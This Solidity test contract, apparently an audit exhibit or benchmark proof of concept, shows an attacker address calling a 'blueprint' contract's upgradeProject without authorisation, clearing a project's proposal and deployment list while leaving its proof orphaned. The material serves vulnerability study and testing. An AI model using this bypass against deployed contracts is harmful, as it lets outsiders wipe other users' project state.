// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_490_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        bytes32 pid = keccak256("proj-l02");
        string memory prop = "base64proposal";
        string memory url = "https://server.example";

        // Normal user creates a project and deployment request.
        bytes32 reqId = blueprint.createProjectIDAndDeploymentRequest(pid, prop, url);

        // Worker accepts the request and submits proof of deployment.
        address worker = address(0xCAFE);
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, reqId);
        vm.prank(worker);
        blueprint.submitProofOfDeployment(pid, reqId, "proofdata");

        assertEq(blueprint.getDeploymentProof(reqId), "proofdata", "proof should exist");

        // Unauthorized attacker resets the project.
        bool ok = _bypass(
            "unauthorizedUpgradeProject",
            address(blueprint),
            abi.encodeCall(blueprint.upgradeProject, (pid))
        );
        assertTrue(ok, "bypass failed");

        // Project deployment linkage is cleared, but the proof remains orphaned.
        (, bytes32 reqProposal, bytes32[] memory depList) = blueprint.getProjectInfo(pid);
        assertEq(reqProposal, bytes32(0), "proposal not reset");
        assertEq(depList.length, 0, "deployment list not cleared");
        assertEq(blueprint.getDeploymentProof(reqId), "proofdata", "proof should remain orphaned");
    }
}
